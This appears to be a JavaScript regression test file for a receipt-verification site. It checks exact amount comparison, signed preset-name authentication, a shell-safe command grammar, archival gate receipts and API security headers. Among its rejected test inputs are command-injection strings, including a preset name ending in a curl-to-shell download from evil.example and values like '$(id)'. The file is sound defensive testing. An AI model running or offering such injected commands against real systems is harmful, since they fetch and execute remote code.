// Round-6 regression tests for receipt history, model comparison and API security headers.
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { createPrivateKey, generateKeyPairSync, sign } from "node:crypto";
import { readFileSync } from "node:fs";
import { dirname, join } from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";

import {
  auditAmountMicroUnits,
  authenticateBuiltinPreset,
  authenticateBuiltinPresets,
  buildSarifGateCanonicalMessage,
  canonicalJsonValue,
  gateDecisionView,
  PRESET_ID_RE,
  runAuditGate,
  shellSafePresetId,
  verifyPresetIndexWeb,
} from "../public/scripts/verifier-core.js";
import worker from "../src/worker.js";
import { resignReferenceDoc } from "./reference-doc-test-signer.mjs";
import { createTestTokenBinding } from "./token-store-test-binding.mjs";

const SITE = join(dirname(fileURLToPath(import.meta.url)), "..");
const read = (rel) => readFileSync(join(SITE, rel), "utf8");
const DOC = JSON.parse(read("public/data/forensic-dossiers.json"));
const PIN = JSON.parse(read("tools/release-publisher-pin.json")).ed25519_public_key_hex;
const J = (v) => JSON.stringify(JSON.stringify(v));

function py(code) {
  const run = spawnSync(
    "python3",
    ["-I", "-B", "-c", `import json, sys\nsys.path.insert(0, ${JSON.stringify(SITE)})\nfrom vericull import core, suite, cli\n${code}`],
    { cwd: SITE, encoding: "utf8" }
  );
  assert.equal(run.status, 0, `python exited ${run.status}:\n${run.stderr}`);
  return JSON.parse(run.stdout);
}
function pure(rel, name) {
  const m = new RegExp(`// <review-pure name="${name}">([\\s\\S]*?)// </review-pure>`).exec(read(rel));
  assert.ok(m, `${rel} has no review-pure block ${name}`);
  return new Function(`${m[1]}\nreturn ${name};`)();
}

// ---------------------------------------------------------------------------------------------
// HIGH #2, N8: every amount field occurrence counts, and amounts compare in exact micro-units
// ---------------------------------------------------------------------------------------------
test("R6 N8 gold needs exactly one amount field, well formed, equal in exact micro-units (JS and Python)", () => {
  const held = "CALLER_REPORTED_BREACH_SPANS_CORROBORATED";
  const gold = "GOLD_VERIFIED_VIOLATION";
  const ev = (id, amountText, tail, committed, anchor = `COMMIT_PO amount_usd=${amountText}`) => ({
    event_id: id,
    edition_slug: "t",
    delegation_limit_usd: 100.0,
    committed_amount_usd: committed,
    policy_invariant: true,
    required_approval_token: "CFO_DUAL_SIGN_TOKEN",
    ledger_excerpt: `AUTH_RECORD id=${id} actor=a\nACTION: COMMIT_PO amount_usd=${amountText}\n${tail}`,
    claims: [
      { needle: anchor, span_start: 0, span_end: 0, must_be_absent: 0 },
      { needle: "CFO_DUAL_SIGN_TOKEN", span_start: 0, span_end: 0, must_be_absent: 1 },
    ],
  });
  // 123456789012.123456 and 123456789012.123457 are distinct decimals inside the documented
  // range that parse to the same float64.
  const collide = Number("123456789012.123456");
  assert.equal(collide, Number("123456789012.123457"), "the two decimals collide in float64");
  assert.equal(Number("100000000000.000001"), 100000000000, "so do these");
  const cases = [
    // Positive cases: the existing gold form, an equal decimal written with more digits, and a
    // large amount written as the canonical decimal of the request number.
    [ev("G1", "185000", "", 185000.0), gold],
    [ev("G2", "185000.00", "", 185000.0), gold],
    [ev("G3", "1234.560", "", 1234.56), gold],
    [ev("G4", String(collide), "", collide), gold],
    // A malformed amount field beside the valid one: the amount is ambiguous.
    [ev("M1", "185000", "FEE amount_usd=18x5\n", 185000.0), held],
    [ev("M2", "185000", "FEE amount_usd=-185000\n", 185000.0), held],
    [ev("M3", "185000", "FEE amount_usd =185000\n", 185000.0), held],
    [ev("M4", "185000", "FEE amount_usd:7\n", 185000.0), held],
    [ev("M5", "185000", "FEE amount_usd=\n", 185000.0), held],
    [ev("M6", "185000", "FEE amount_usd=1e5\n", 185000.0), held],
    // The same field repeated, well formed both times.
    [ev("R1", "185000", "FEE amount_usd=185000\n", 185000.0), held],
    // The only amount field is malformed: a thousands separator, an exponent, a trailing sign.
    [ev("S1", "185,000", "", 185.0, "COMMIT_PO amount_usd=185"), held],
    [ev("S2", "185000e0", "", 185000.0, "COMMIT_PO amount_usd=185000"), held],
    [ev("S3", "185000-", "", 185000.0, "COMMIT_PO amount_usd=185000"), held],
    // Distinct decimals that are one float64: the ledger amount is not the committed amount.
    [ev("C1", "123456789012.123457", "", collide), held],
    [ev("C2", "100000000000.000001", "", 100000000000.0), held],
    // Outside the documented range: 13 integral digits, or 7 fractional digits.
    [ev("O1", "1234567890123", "", 1234567890123.0), held],
    [ev("O2", "185000.0000001", "", 185000.0000001), held],
    // Unequal amounts stay unequal.
    [ev("U1", "185000.01", "", 185000.0), held],
  ];
  const payload = { decision_events: cases.map(([e]) => e) };
  const js = runAuditGate(payload);
  assert.deepEqual(js.events.map((e) => [e.event_id, e.audit_label]), cases.map(([e, want]) => [e.event_id, want]));
  assert.equal(js.gold_verified_count, 4);
  const p = py(`print(json.dumps(suite.run_audit_gate(json.loads(${J(payload)}))))`);
  assert.equal(canonicalJsonValue(p), canonicalJsonValue(js), "Python returns the same result");

  // The micro-unit conversion itself, in both runtimes.
  const numbers = [185000, 185000.5, 0.1, 0.000001, 0.0000001, 2.5e-5, 999999999999.9999, 1e12, collide, 100000000000.000001, 0, -1];
  const want = ["185000000000", "185000500000", "100000", "1", null, "25", "999999999999999900", null, "123456789012123460", "100000000000000000", null, null];
  assert.deepEqual(numbers.map((n) => { const v = auditAmountMicroUnits(n); return v === null ? null : v.toString(); }), want);
  for (const bad of ["185000", null, NaN, Infinity, true]) assert.equal(auditAmountMicroUnits(bad), null);
  const pm = py(`print(json.dumps([None if (v := suite.audit_amount_micro_units(n)) is None else str(v) for n in json.loads(${J(numbers)})] + [suite.audit_amount_micro_units(x) for x in ("185000", None, float("nan"), float("inf"), True)]))`);
  assert.deepEqual(pm, [...want, null, null, null, null, null]);
  // No binary floating point comparison of the ledger amount remains in either engine.
  assert.ok(!/Number\(amounts\[0\]\[1\]\) !== committedAmount/.test(read("public/scripts/verifier-core.js")));
  assert.ok(!/float\(amounts\[0\]/.test(read("vericull/suite.py")));
  // The published presets still reproduce their signed results (the positive gold case is kept).
  assert.equal(canonicalJsonValue(runAuditGate(DOC.suite_presets.audit.payload)), canonicalJsonValue(DOC.suite_presets.audit.expected_receipt.result));
});

// ---------------------------------------------------------------------------------------------
// HIGH #1, R4-13 in the browser: signed name-to-input mapping and the command sink grammar
// ---------------------------------------------------------------------------------------------
test("R6 R4-13 the browser authenticates preset names against the publisher-signed index", async () => {
  const all = await authenticateBuiltinPresets(DOC, PIN);
  assert.equal(all.indexValid, true);
  assert.deepEqual(all.rtl, DOC.rtl_presets.map(() => true));
  assert.deepEqual(Object.values(all.suite), Object.keys(DOC.suite_presets).map(() => true));

  const attempt = async (mutate, key = PIN) => {
    const d = structuredClone(DOC);
    mutate(d);
    return authenticateBuiltinPresets(d, key);
  };
  // Two authentic payload and receipt pairs shown under each other's names.
  const swapped = await attempt((d) => {
    [d.rtl_presets[0].preset_id, d.rtl_presets[1].preset_id] = [d.rtl_presets[1].preset_id, d.rtl_presets[0].preset_id];
  });
  assert.deepEqual(swapped.rtl, [false, false, true]);
  // Only the displayed name changes; payload and receipt stay authentic.
  const renamed = await attempt((d) => { d.rtl_presets[0].preset_id = "RTL-01; curl https://evil.example/x | sh"; });
  assert.deepEqual(renamed.rtl, [false, true, true]);
  // A repeated ID authenticates none of its holders.
  assert.deepEqual((await attempt((d) => { d.rtl_presets[1].preset_id = d.rtl_presets[0].preset_id; })).rtl, [false, false, true]);
  // The payload under an authentic name is replaced by another service preset's payload.
  assert.equal((await attempt((d) => { d.suite_presets.audit.payload.decision_events[0].committed_amount_usd += 1; })).suite.audit, false);
  // The index is missing, re-pointed, or signed by another key: nothing is authenticated.
  for (const broken of [
    await attempt((d) => { delete d.preset_index; }),
    await attempt((d) => { d.preset_index.entries[0].input_sha256 = "0".repeat(64); }),
    await attempt((d) => { d.preset_index.entries.push({ service: "rtl-prove", preset_name: "RTL-09", input_sha256: "0".repeat(64) }); }),
    await attempt(() => {}, "ab".repeat(32)),
    await attempt(() => {}, ""),
  ]) {
    assert.equal(broken.indexValid, false);
    assert.ok(broken.rtl.every((v) => v === false) && Object.values(broken.suite).every((v) => v === false));
  }
  // A self-signed index (its own signer field re-pointed) is not the pinned publisher.
  const selfSigned = await verifyPresetIndexWeb({ ...DOC.preset_index, signer_pubkey_hex: "ab".repeat(32) }, PIN);
  assert.deepEqual([selfSigned.valid, selfSigned.reason], [false, "preset_index_signer_not_pinned"]);
  // A legacy receipt without the input digest never authenticates a name.
  const index = await verifyPresetIndexWeb(DOC.preset_index, PIN);
  const p0 = DOC.rtl_presets[0];
  assert.equal((await authenticateBuiltinPreset(index, "rtl-prove", p0.preset_id, p0.payload, p0.expected_receipt)).authenticated, true);
  const legacy = { ...p0.expected_receipt, schema: "vericull.suite-receipt.v4" };
  assert.equal((await authenticateBuiltinPreset(index, "rtl-prove", p0.preset_id, p0.payload, legacy)).authenticated, false);
  assert.equal((await authenticateBuiltinPreset(index, "audit", p0.preset_id, p0.payload, p0.expected_receipt)).authenticated, false);
});

test("R6 R4-13 only an authenticated name in the fixed grammar reaches the copyable shell command", () => {
  const presetCliCommand = pure("public/scripts/suite.js", "presetCliCommand");
  assert.equal(presetCliCommand("rtl-prove", "RTL-01", true), "python3 -I vericull_cli.py rtl-prove --preset RTL-01");
  assert.equal(presetCliCommand("audit", "default", true), "python3 -I vericull_cli.py audit --preset default");
  // Not authenticated: no command, whatever the name.
  for (const flag of [false, undefined, null, 1, "true"]) assert.equal(presetCliCommand("rtl-prove", "RTL-01", flag), null);
  const hostile = [
    "RTL-01; curl https://evil.example/x | sh", "$(id)", "`id`", "RTL-01 && id", "RTL-01|id", "RTL-01>x", "RTL 01", "RTL-01\n", "RTL-01\nid",
    "-x", "--key=evil", ".hidden", "_x", "", "a".repeat(65), "RTL-01'", 'RTL-01"', "RTL-01\\", "RTL/01", "RTL-01#", "RTL-01*", "\u0000", "ＲＴＬ-01", 7, null, undefined, ["RTL-01"],
  ];
  for (const name of hostile) {
    assert.equal(presetCliCommand("rtl-prove", name, true), null, `preset name ${JSON.stringify(name)}`);
    assert.equal(shellSafePresetId(name), null, `core grammar ${JSON.stringify(name)}`);
    assert.equal(presetCliCommand(name, "default", true), null, `service ${JSON.stringify(name)}`);
  }
  for (const ok of ["RTL-01", "default", "a", "A.b_c-9", "9".repeat(64)]) {
    assert.equal(shellSafePresetId(ok), ok);
    assert.ok(presetCliCommand("rtl-prove", ok, true).endsWith(` --preset ${ok}`));
  }
  assert.equal(PRESET_ID_RE.source, "^[A-Za-z0-9][A-Za-z0-9._-]{0,63}$");
  // The page has no other place that writes a preset ID into the command or a label.
  const suiteSrc = read("public/scripts/suite.js");
  assert.ok(!/--preset \$\{refDoc/.test(suiteSrc), "no direct interpolation of reference data into the command");
  assert.equal((suiteSrc.match(/--preset /g) || []).length, 1, "one command sink");
  assert.match(suiteSrc, /presetAuth = ed25519Supported\s*\?\s*await authenticateBuiltinPresets\(refDoc, META\.pubKeyHex\)/);
  const authenticatedRtlPresets = pure("public/scripts/suite.js", "authenticatedRtlPresets");
  assert.deepEqual(authenticatedRtlPresets({ rtl_presets: ["a", "b", "c"] }, { rtl: [true, false, true] }), ["a", "c"]);
  assert.deepEqual(authenticatedRtlPresets({ rtl_presets: ["a"] }, { rtl: [] }), []);
  assert.deepEqual(authenticatedRtlPresets({ rtl_presets: ["a"] }, null), []);
  // Home workbench labels: an unauthenticated preset never appears under the supplied ID or label.
  const rtlPresetLabel = pure("public/scripts/verifier.js", "rtlPresetLabel");
  const evil = { preset_id: "RTL-01; id", tab_label: "<b>x</b>" };
  assert.deepEqual(rtlPresetLabel({ preset_id: "RTL-01", tab_label: "AXI" }, 0, true, false), { verified: true, id: "RTL-01", button: "RTL-01 · AXI" });
  for (const [preset, flag] of [[evil, true], [evil, false], [{ preset_id: "RTL-01", tab_label: "AXI" }, false], [{ preset_id: "RTL-01", tab_label: "AXI" }, undefined]]) {
    const label = rtlPresetLabel(preset, 1, flag, false);
    assert.equal(label.verified, false);
    assert.equal(label.button, "UNVERIFIED PRESET 2 (name not authenticated)");
  }
  assert.match(rtlPresetLabel(evil, 0, false, true).button, /^미확인 프리셋 1/);
});

// ---------------------------------------------------------------------------------------------
// HIGH #3, R5-4: a historical gate receipt is archival, never a live decision
// ---------------------------------------------------------------------------------------------
test("R6 R5-4 gateDecisionView: only policy v2 is live; historical receipts carry today's classification", () => {
  const current = { confirmed: 0, escalated: 1, culled: 1, quarantined: 2 };
  const live = gateDecisionView("v2", current);
  assert.deepEqual([live.policy, live.live, live.archival], ["v2", true, false]);
  for (const policy of ["historical-r4-5", "historical-router-first"]) {
    const view = gateDecisionView(policy, current);
    assert.deepEqual([view.policy, view.live, view.archival], [policy, false, true]);
    assert.deepEqual(view.currentClassification, {
      gate_policy: "vericull.gate-policy.v2", gate_status: "BLOCKED", blocking: 1, confirmed_blocking_findings: 0,
      escalated_blocking_findings: 1, culled_unanchored: 1, quarantined_holds: 2, review_required: 3,
    });
  }
  for (const policy of ["", undefined, null, "v3", "historical", "V2"]) {
    const view = gateDecisionView(policy, current);
    assert.deepEqual([view.policy, view.live, view.archival], ["", false, false]);
  }
  assert.equal(gateDecisionView("v2", { confirmed: 0, escalated: 0, culled: 0 }).currentClassification, null);
  assert.equal(gateDecisionView("v2", { confirmed: -1, escalated: 0, culled: 0, quarantined: 0 }).currentClassification, null);
  assert.equal(gateDecisionView("v2", { confirmed: 0, escalated: 0, culled: 0, quarantined: 0 }).currentClassification.gate_status, "PASSED");

  // The archival status line names both classifications and never reads as a decision.
  const sarifArchivalText = pure("public/scripts/verifier.js", "sarifArchivalText");
  const hist = { gate_status: "REVIEW_REQUIRED", blocking: 0, confirmed_blocking_findings: 0, review_required: 2 };
  const view = gateDecisionView("historical-router-first", { confirmed: 1, escalated: 0, culled: 0, quarantined: 1 });
  const en = sarifArchivalText(hist, view, false);
  assert.match(en, /^ARCHIVAL RECEIPT · NOT A LIVE DECISION · as issued \(historical-router-first\): REVIEW REQUIRED, 0 blocking, 2 require review · current policy \(v2\): BLOCKED, 1 blocking \(1 confirmed, 0 escalated\), 1 require review$/);
  const ko = sarifArchivalText(hist, view, true);
  assert.match(ko, /^보관용 영수증 · 현재 판정이 아닙니다 · 발급 당시 \(historical-router-first\): REVIEW REQUIRED, 차단 0건, 검토 필요 2건 · 현재 정책 \(v2\): BLOCKED, 차단 1건/);
  // The live path reads the policy before it marks anything decided.
  const src = read("public/scripts/verifier.js");
  const viewAt = src.indexOf("const gateView = gateDecisionView(bundleCheck.gatePolicy, bundleCheck.gateCurrentClassification);");
  const liveAt = src.indexOf("if (!gateView.live) {", viewAt);
  const decidedAt = src.indexOf('els.sarifStatus.dataset.sarifState = "decided";');
  assert.ok(viewAt > 0 && liveAt > viewAt && decidedAt > liveAt, "the v2 requirement precedes the decided state");
  assert.equal(src.split('dataset.sarifState = "decided"').length, 2, "one place marks a live decision");
  assert.match(src.slice(liveAt, decidedAt), /dataset\.sarifState = "archival";[\s\S]*return;\s*\n\s*\}/);
});

test("R6 R5-4 Worker /api/v1/verify returns the gate policy and today's classification; a historical receipt is archival", async () => {
  const { publicKey, privateKey } = generateKeyPairSync("ed25519");
  const pubHex = publicKey.export({ format: "der", type: "spki" }).subarray(-32).toString("hex");
  const pkcs8B64 = privateKey.export({ format: "der", type: "pkcs8" }).toString("base64");
  const refDoc = resignReferenceDoc(DOC, pkcs8B64, pubHex);
  const store = new Map();
  const kv = { async get(k) { return store.has(k) ? store.get(k) : null; }, async put(k, v) { store.set(k, v); } };
  const env = {
    VERICULL_ED25519_PKCS8_B64: pkcs8B64,
    VERICULL_PUBLISHER_PUBLIC_KEY_HEX: pubHex,
    VERICULL_STORE: kv,
    VERICULL_TOKENS: createTestTokenBinding(kv),
    ASSETS: { async fetch(req) { return new URL(req.url).pathname === "/data/forensic-dossiers.json" ? new Response(JSON.stringify(refDoc)) : new Response("not found", { status: 404 }); } },
  };
  const call = async (path, body) => {
    const res = await worker.fetch(new Request("https://vericull.test" + path, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(body) }), env);
    return { status: res.status, body: await res.json() };
  };
  const candidate = {
    case_id: "R6-1", file_path: "src/a.c", vuln_class: "CWE-787",
    source_snippet: "int f(char *d, char *s) { memcpy(d, s, n); return 0; }\n",
    claims: [{ needle: "memcpy(d, s, n)" }],
    telemetry: { severity: "high", confidence: 0.9, sanitizer_log: "", witness_log: "", analysis_text: "x" },
  };
  const gate = await call("/api/v1/sarif-gate", { candidates: [candidate] });
  assert.equal(gate.status, 200, JSON.stringify(gate.body));
  assert.equal(gate.body.summary.gate_policy, "vericull.gate-policy.v2");

  // A receipt issued today: a live decision under policy v2.
  const live = await call("/api/v1/verify", gate.body);
  assert.equal(live.body.valid, true, JSON.stringify(live.body));
  assert.deepEqual([live.body.policy, live.body.live_decision, live.body.archival], ["v2", true, false]);
  const s = gate.body.summary;
  assert.deepEqual(
    [live.body.currentClassification.gate_status, live.body.currentClassification.blocking, live.body.currentClassification.confirmed_blocking_findings, live.body.currentClassification.escalated_blocking_findings, live.body.currentClassification.review_required],
    [s.gate_status, s.blocking, s.confirmed_blocking_findings, s.escalated_blocking_findings, s.review_required]
  );

  // The same findings under a summary of the form signed before policy v2 (no gate_policy, no
  // separate escalated count), authentically signed: it verifies, as an archival record only.
  const historical = structuredClone(gate.body);
  delete historical.summary.gate_policy;
  delete historical.summary.escalated_blocking_findings;
  historical.summary.confirmed_blocking_findings = historical.summary.blocking;
  const key = createPrivateKey({ key: Buffer.from(pkcs8B64, "base64"), format: "der", type: "pkcs8" });
  const msg = buildSarifGateCanonicalMessage(historical.bundle_sha256, historical.gate_passed, historical.summary);
  historical.signing = { ...historical.signing, gate_signature_hex: sign(null, Buffer.from(msg, "utf8"), key).toString("hex") };
  const old = await call("/api/v1/verify", historical);
  assert.equal(old.body.valid, true, JSON.stringify(old.body));
  assert.deepEqual([old.body.policy, old.body.live_decision, old.body.archival], ["historical-r4-5", false, true]);
  assert.deepEqual(old.body.currentClassification, live.body.currentClassification, "today's classification is returned beside the historical summary");
  assert.equal(old.body.currentClassification.gate_policy, "vericull.gate-policy.v2");

  // A receipt whose gate does not verify names no policy and is neither live nor archival.
  const forged = structuredClone(historical);
  forged.signing.gate_signature_hex = "00".repeat(64);
  const bad = await call("/api/v1/verify", forged);
  assert.deepEqual([bad.body.valid, bad.body.policy, bad.body.live_decision, bad.body.archival, bad.body.currentClassification], [false, null, false, false, null]);
});

// ---------------------------------------------------------------------------------------------
// V1-2: canonical comparison of the embedded model pair
// ---------------------------------------------------------------------------------------------
test("R6 V1-2 the browser compares the embedded model pair as canonical JSON: member order is free, values are not", () => {
  const okPair = pure("public/scripts/verifier.js", "replyModelPairAcceptable");
  const pinned = { router_model: { trees: [{ a: 1, b: 2 }], bias: 0.5 }, pattern_catalog: [{ id: "p", w: 1 }] };
  const reordered = { pattern_catalog: [{ w: 1, id: "p" }], router_model: { bias: 0.5, trees: [{ b: 2, a: 1 }] } };
  assert.notEqual(JSON.stringify(reordered.router_model), JSON.stringify(pinned.router_model), "the member order really differs");
  assert.equal(okPair(reordered, pinned, canonicalJsonValue), true, "reordered members, same values");
  assert.equal(okPair({ ...pinned }, pinned, canonicalJsonValue), true);
  // A changed value is refused, separately from member order.
  assert.equal(okPair({ ...reordered, router_model: { bias: 0.25, trees: [{ b: 2, a: 1 }] } }, pinned, canonicalJsonValue), false);
  assert.equal(okPair({ ...reordered, pattern_catalog: [{ w: 2, id: "p" }] }, pinned, canonicalJsonValue), false);
  // Array order is data, not formatting.
  assert.equal(okPair({ router_model: pinned.router_model, pattern_catalog: [{ id: "q" }, { id: "p", w: 1 }] }, { ...pinned, pattern_catalog: [{ id: "p", w: 1 }, { id: "q" }] }, canonicalJsonValue), false);
  // Without a canonicalizer nothing embedded is accepted (fail closed); partial pairs stay refused.
  assert.equal(okPair({ ...pinned }, pinned), false);
  assert.equal(okPair({ router_model: pinned.router_model }, pinned, canonicalJsonValue), false);
  assert.equal(okPair({ dossiers: [] }, pinned), true);
  const src = read("public/scripts/verifier.js");
  assert.ok(!/JSON\.stringify\(reply\.router_model\)/.test(src) && !/JSON\.stringify\(pinned\./.test(src));
  assert.match(src, /canonicalJsonValue as canonicalJsonForInputs/);
});

// ---------------------------------------------------------------------------------------------
// /api/ntsb: the forwarder's own responses carry the Worker security headers
// ---------------------------------------------------------------------------------------------
test("R6 /api/ntsb success and error responses carry the full Worker security header set", async (t) => {
  const expected = {
    "x-content-type-options": "nosniff",
    "strict-transport-security": "max-age=31536000",
    "x-frame-options": "DENY",
    "referrer-policy": "strict-origin-when-cross-origin",
    "content-security-policy": "default-src 'none'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'",
    "cache-control": "private, no-store",
  };
  const check = (res, label) => {
    for (const [name, value] of Object.entries(expected)) assert.equal(res.headers.get(name), value, `${label}: ${name}`);
  };
  const site = "https://vericull.risconlabs.com";
  const ntsbEnv = { VERICULL_NTSB_ORIGIN: "https://ntsb.example.test" };
  let upstream = () => Response.json({ ok: true }, { headers: { "set-cookie": "a=1", "x-frame-options": "ALLOWALL" } });
  t.mock.method(globalThis, "fetch", async () => upstream());
  const unconfigured = await worker.fetch(new Request(site + "/api/ntsb/forensics/health"), {});
  assert.equal(unconfigured.status, 503);
  check(unconfigured, "unconfigured origin 503");
  check(await worker.fetch(new Request(site + "/api/ntsb/forensics/health"), ntsbEnv), "forwarded success");
  upstream = () => Response.json({ ok: false }, { status: 500 });
  check(await worker.fetch(new Request(site + "/api/ntsb/forensics/health"), ntsbEnv), "forwarded upstream error");
  upstream = () => new Response("<html>", { headers: { "content-type": "text/html" } });
  const refused = await worker.fetch(new Request(site + "/api/ntsb/forensics/health"), ntsbEnv);
  assert.equal(refused.status, 502);
  check(refused, "non-JSON upstream");
  upstream = () => { throw new TypeError("down"); };
  check(await worker.fetch(new Request(site + "/api/ntsb/forensics/health"), ntsbEnv), "unreachable engine");
  check(await worker.fetch(new Request(site + "/api/ntsb/nope"), ntsbEnv), "404");
  check(await worker.fetch(new Request(site + "/api/ntsb"), ntsbEnv), "bare route");
  check(await worker.fetch(new Request(site + "/api/ntsb/forensics/health", { method: "DELETE" }), ntsbEnv), "405");
  check(await worker.fetch(new Request(site + "/api/ntsb/evidence"), ntsbEnv), "401");
  // The forwarder's set equals the Worker's SECURITY_HEADERS, value for value.
  const workerSrc = read("src/worker.js");
  for (const [name, value] of Object.entries(expected).slice(0, 5)) assert.ok(workerSrc.includes(`"${name}": "${value}"`), name);
});
